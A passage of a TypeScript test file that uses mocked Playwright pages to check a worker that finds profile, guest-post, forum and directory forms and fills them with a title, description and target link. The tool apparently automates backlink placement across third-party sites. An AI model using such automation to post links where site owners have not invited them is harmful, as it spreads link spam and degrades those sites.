          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    try {
      await runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "followPlacementInstructions",
          recipe: { placementType: "profile", submitUrls: [slowUrl] },
          descriptionValue: "{{description}}",
          linkValue: "{{plainUrl}}",
          timeoutMs: 1000,
          fallbackToProfileDiscovery: true
        },
        job,
        state
      );
    } finally {
      nowSpy.mockRestore();
    }

    expect(page.goto).toHaveBeenCalledWith(slowUrl, expect.any(Object));
    expect(fills.length).toBeGreaterThan(0);
    expect(fills.every((url) => url === profileUrl)).toBe(true);
    expect(state.placedUrl).toBe(profileUrl);
  });

  it("tries directory submit fallback pages and fills listing fields", async () => {
    let currentUrl = "https://site.example/dashboard";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/submit"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/submit"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return empty;
        if (selector.includes("input[type='url']")) return link;
        if (selector.includes("textarea")) return description;
        if (selector.includes("input[name*='title'")) return title;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/submit", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "title", value: "Target ] <Anchor>" },
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/submit");
    expect(state.placedUrl).toBe("https://site.example/submit");
  });

  it("uses workbook public examples to try blog submission pages", async () => {
    let currentUrl = "https://site.example/dashboard";
    const publicUrl = "https://site.example/read-blog/20372";
    const fills: Array<{ field: string; value: string }> = [];
    const workbookJob = {
      ...job,
      site: {
        ...job.site,
        scenarios: [
          {
            id: "scenario-1",
            version: 1,
            status: "active",
            schema: { noLegacyTemplateWorkbookExampleUrls: ["https://site.example/read-blog/1371"] }
          }
        ]
      }
    } satisfies WorkerJobPayload;
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/create-blog"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/create-blog"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/create-blog" ? ["https://site.example/contact-us", publicUrl] : []))
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        if (selector.includes("input[type='url']")) return link;
        if (selector.includes("textarea")) return description;
        if (selector.includes("input[name*='title'")) return title;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      workbookJob,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/create-blog", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "title", value: "Target ] <Anchor>" },
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
    expect(state.profileUrl).toBe(publicUrl);
    expect(state.placedUrl).toBe(publicUrl);
  });

  it("prefers workbook content placement over visible profile fields", async () => {
    let currentUrl = "https://site.example/profile/edit";
    const publicUrl = "https://site.example/read-blog/20372";
    const fills: Array<{ field: string; value: string }> = [];
    const workbookJob = {
      ...job,
      site: {
        ...job.site,
        scenarios: [
          {
            id: "scenario-1",
            version: 1,
            status: "active",
            schema: { noLegacyTemplateWorkbookExampleUrls: ["https://site.example/read-blog/1371"] }
          }
        ]
      }
    } satisfies WorkerJobPayload;
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/profile/edit" || currentUrl === "https://site.example/guest-post"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/profile/edit" || currentUrl === "https://site.example/guest-post"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => {
        if (currentUrl === "https://site.example/profile/edit") return ["https://site.example/guest-post"];
        if (currentUrl === "https://site.example/guest-post") return [publicUrl];
        return [];
      })
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        if (selector.includes("input[type='url']")) return link;
        if (selector.includes("textarea")) return description;
        if (selector.includes("input[name*='title'")) return title;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      workbookJob,
      state
    );

    expect(page.goto).toHaveBeenNthCalledWith(1, "https://site.example/guest-post", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "title", value: "Target ] <Anchor>" },
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
    expect(state.profileUrl).toBe(publicUrl);
    expect(state.placedUrl).toBe(publicUrl);
  });

  it("follows placement instructions from a workbook content recipe", async () => {
    let currentUrl = "https://site.example/dashboard";
    const publicUrl = "https://site.example/read-blog/20372";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/guest-post"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const submit = {
      first: () => submit,
      nth: () => submit,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/guest-post"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/guest-post" ? [publicUrl] : []))
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        if (selector.includes("input[name='url']")) return link;
        if (selector.includes("textarea[name='body']")) return description;
        if (selector.includes("input[name='title']")) return title;
        if (selector.includes("button[type='submit']")) return submit;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: {
          placementType: "content",
          submitPaths: ["/guest-post"],
          publicUrlExamples: ["https://site.example/read-blog/1371"],
          titleSelectors: ["input[name='title']"],
          descriptionSelectors: ["textarea[name='body']"],
          linkSelectors: ["input[name='url']"],
          submitSelectors: ["button[type='submit']"]
        },
        titleValue: "{{anchor}}",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/guest-post", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "title", value: "Target ] <Anchor>" },
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
    expect(state.profileUrl).toBe(publicUrl);
    expect(state.placedUrl).toBe(publicUrl);
  });

  it("does not accept a private or unrelated URL as a read-blog placement", async () => {
    let currentUrl = "https://site.example/dashboard";
    const makeField = (mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/create-blog"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async () => undefined),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField({ tag: "input", inputType: "text", contentEditable: false });
    const description = makeField({ tag: "textarea", inputType: "", contentEditable: false });
    const submit = {
      first: () => submit,
      nth: () => submit,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/create-blog"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => {
        currentUrl = "https://site.example/contact-us";
      }),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = { ...empty, count: vi.fn(async () => 1) };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => false),
      content: vi.fn(async () => "<html><body>not published</body></html>"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return empty;
        if (selector.includes("textarea[name='blog_content']")) return description;
        if (selector.includes("input[name='blog_title']")) return title;
        if (selector.includes("button[type='submit']")) return submit;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "followPlacementInstructions",
          recipe: {
            fingerprint: "read_blog_family:content",
            placementType: "content",
            submitPaths: ["/create-blog"],
            publicUrlExamples: ["https://site.example/read-blog/1371"],
            publicPathHints: ["/read-blog/"],
            titleSelectors: ["input[name='blog_title']"],
            descriptionSelectors: ["textarea[name='blog_content']"],
            submitSelectors: ["button[type='submit']"]
          },
          linkValue: "{{plainUrl}}",
          timeoutMs: 10_000,
          strictRecipeSelectors: true
        },
        job,
        state
      )
    ).rejects.toMatchObject({ context: expect.objectContaining({ manualReviewCode: "placement_instructions_unresolved" }) });
    expect(page.goto.mock.calls.map(([url]) => url)).toEqual(["https://site.example/create-blog"]);
    expect(state.placedUrl).toBeUndefined();
    expect(state.profileUrl).toBeUndefined();
  });

  it("prefers discovered high-intent submit links before generic content fallback paths", async () => {
    let currentUrl = "https://site.example/";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/write"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const submit = {
      first: () => submit,
      nth: () => submit,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/write"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/" ? ["https://site.example/write"] : []))
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => false),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        if (selector.includes("input[name='url']")) return link;
        if (selector.includes("textarea[name='body']")) return description;
        if (selector.includes("input[name='title']")) return title;
        if (selector.includes("button[type='submit']")) return submit;
        return empty;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: {
          placementType: "content",
          submitPaths: ["/posts/create", "/write"],
          publicUrlExamples: ["https://site.example/old-root-article"],
          titleSelectors: ["input[name='title']"],
          descriptionSelectors: ["textarea[name='body']"],
          linkSelectors: ["input[name='url']"],
          submitSelectors: ["button[type='submit']"]
        },
        titleValue: "{{anchor}}",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      job,
      {}
    );

    expect(page.goto).toHaveBeenNthCalledWith(1, "https://site.example/write", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(expect.arrayContaining([{ field: "title", value: "Target ] <Anchor>" }]));
  });

  it("prioritizes write pages before generic post/add fallback paths for content recipes", async () => {
    let currentUrl = "https://site.example/";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/write"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const submit = {
      first: () => submit,
      nth: () => submit,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/write"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => false),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return empty;
        if (selector.includes("textarea[name='body']")) return description;
        if (selector.includes("input[name='title']")) return title;
        if (selector.includes("button[type='submit']")) return submit;
        return empty;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: {
          placementType: "content",
          submitPaths: ["/post/add", "/posts/create", "/write"],
          publicUrlExamples: ["https://site.example/old-root-article"],
          titleSelectors: ["input[name='title']"],
          descriptionSelectors: ["textarea[name='body']"],
          submitSelectors: ["button[type='submit']"]
        },
        titleValue: "{{anchor}}",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      job,
      {}
    );

    expect(page.goto).toHaveBeenNthCalledWith(1, "https://site.example/write", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).not.toHaveBeenCalledWith("https://site.example/post/add", expect.anything());
    expect(fills).toEqual(expect.arrayContaining([{ field: "description", value: "Profile description\n\nhttps://target.example/page?x=1 2" }]));
  });

  it("derives query-based forum submission URLs from workbook examples", async () => {
    let currentUrl = "https://design-fixture-a.example/";
    let placed = false;
    const submitUrl = "https://design-fixture-a.example/?p=forum_post&forum_id=9";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === submitUrl),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
          if (field === "link") placed = true;
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const submit = {
      first: () => submit,
      nth: () => submit,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === submitUrl),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => placed && currentUrl === submitUrl),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return empty;
        if (selector.includes("input[name='url']")) return link;
        if (selector.includes("textarea[name='body']")) return description;
        if (selector.includes("input[name='title']")) return title;
        if (selector.includes("button[type='submit']")) return submit;
        return empty;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: {
          placementType: "content",
          publicUrlExamples: ["https://design-fixture-a.example/?responsesPage=2&post_id=267192&p=forum_post&forum_id=9"],
          titleSelectors: ["input[name='title']"],
          descriptionSelectors: ["textarea[name='body']"],
          linkSelectors: ["input[name='url']"],
          submitSelectors: ["button[type='submit']"]
        },
        titleValue: "{{anchor}}",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      {
        ...job,
        site: { ...job.site, domain: "design-fixture-a.example", url: "https://design-fixture-a.example/" }
      },
      {}
    );

    expect(page.goto).toHaveBeenNthCalledWith(1, submitUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(expect.arrayContaining([{ field: "link", value: "https://target.example/page?x=1 2" }]));
  });

  it("uses asp.net profile examples to try profile edit pages", async () => {
    let currentUrl = "https://forum-fixture-e.example/";
    let placed = false;
    const editUrl = "https://forum-fixture-e.example/profile.aspx?mode=editprofile";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === editUrl),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
          if (field === "link") placed = true;
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === editUrl),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => placed && currentUrl === editUrl),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return empty;
        if (selector.includes("input[type='url']")) return link;
        if (selector.includes("textarea")) return description;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "discoverAndFillProfilePlacement",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000,
        exampleProfileUrls: ["https://forum-fixture-e.example/profile.aspx?id=08dc26ed5b55f7b1ab60301a0861f1cc"]
      },
      {
        ...job,
        site: { ...job.site, domain: "forum-fixture-e.example", url: "https://forum-fixture-e.example/" }
      },
      state
    );

    expect(page.goto).toHaveBeenCalledWith(editUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(expect.arrayContaining([{ field: "link", value: "https://target.example/page?x=1 2" }]));
    expect(state.placedUrl).toBe(editUrl);
  });

  it("does not fall back to profile discovery for unresolved content placement recipes", async () => {
    let currentUrl = "https://site.example/";
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => false),
      waitForTimeout: vi.fn(async () => undefined),
      content: vi.fn(async () => "<html><body>not found</body></html>"),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        return empty;
      })
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "followPlacementInstructions",
          recipe: {
            placementType: "content",
            submitPaths: ["/post/add"],
            publicUrlExamples: ["https://site.example/old-root-article"]
          },
          titleValue: "{{anchor}}",
          descriptionValue: "{{description}}",
          linkValue: "{{plainUrl}}",
          timeoutMs: 1000,
          fallbackToProfileDiscovery: true
        },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      message: "Could not follow placement instructions",
      context: expect.objectContaining({ manualReviewCode: "placement_instructions_unresolved" })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("resolves submitted directory forms to a public placement URL", async () => {
    let currentUrl = "https://site.example/dashboard";
    const publicUrl = "https://site.example/listings/target-anchor";
    const fills: Array<{ field: string; value: string }> = [];
    const makeField = (field: string, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      const locator = {
        first: () => locator,
        nth: () => locator,
        count: vi.fn(async () => 1),
        isVisible: vi.fn(async () => currentUrl === "https://site.example/submit"),
        waitFor: vi.fn(async () => undefined),
        evaluate: vi.fn(async () => {
          evaluateCalls += 1;
          return evaluateCalls === 1 ? true : mode;
        }),
        fill: vi.fn(async (value: string) => {
          fills.push({ field, value });
        }),
        click: vi.fn(async () => undefined)
      };
      return locator;
    };
    const title = makeField("title", { tag: "input", inputType: "text", contentEditable: false });
    const description = makeField("description", { tag: "textarea", inputType: "", contentEditable: false });
    const link = makeField("link", { tag: "input", inputType: "url", contentEditable: false });
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => currentUrl === "https://site.example/submit"),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
